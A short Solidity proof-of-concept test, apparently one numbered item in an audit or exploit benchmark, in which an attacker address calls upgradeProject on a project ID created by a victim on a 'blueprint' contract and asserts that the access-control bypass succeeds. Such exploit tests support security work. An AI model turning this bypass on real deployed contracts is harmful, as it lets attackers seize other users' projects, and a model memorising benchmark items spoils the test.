// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("attackerUpgradesVictimProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");
    }
}
